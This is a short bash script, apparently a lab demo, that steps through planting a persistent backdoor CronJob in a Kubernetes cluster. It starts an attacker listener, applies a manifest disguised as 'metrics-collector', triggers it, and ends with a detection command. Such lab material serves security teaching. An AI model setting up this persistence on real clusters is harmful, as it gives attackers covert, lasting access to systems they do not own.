#!/usr/bin/env bash
echo "=== CronJob Backdoor Persistence ==="
echo ""
echo "--- Step 1: Start attacker listener ---"
echo "python3 listener.py 9999"
echo "(Run in a separate terminal)"
echo ""
echo "--- Step 2: Deploy backdoor CronJob ---"
kubectl apply -f backdoor-cronjob.yaml
echo ""
echo "--- Step 3: Verify it's deployed ---"
kubectl get cronjobs
echo ""
echo "--- Step 4: Wait for execution (runs every 10 min) ---"
echo "Or trigger manually:"
echo "kubectl create job --from=cronjob/metrics-collector test-run"
echo ""
echo "--- Detection ---"
echo "kubectl get cronjobs -A --sort-by=.metadata.creationTimestamp"
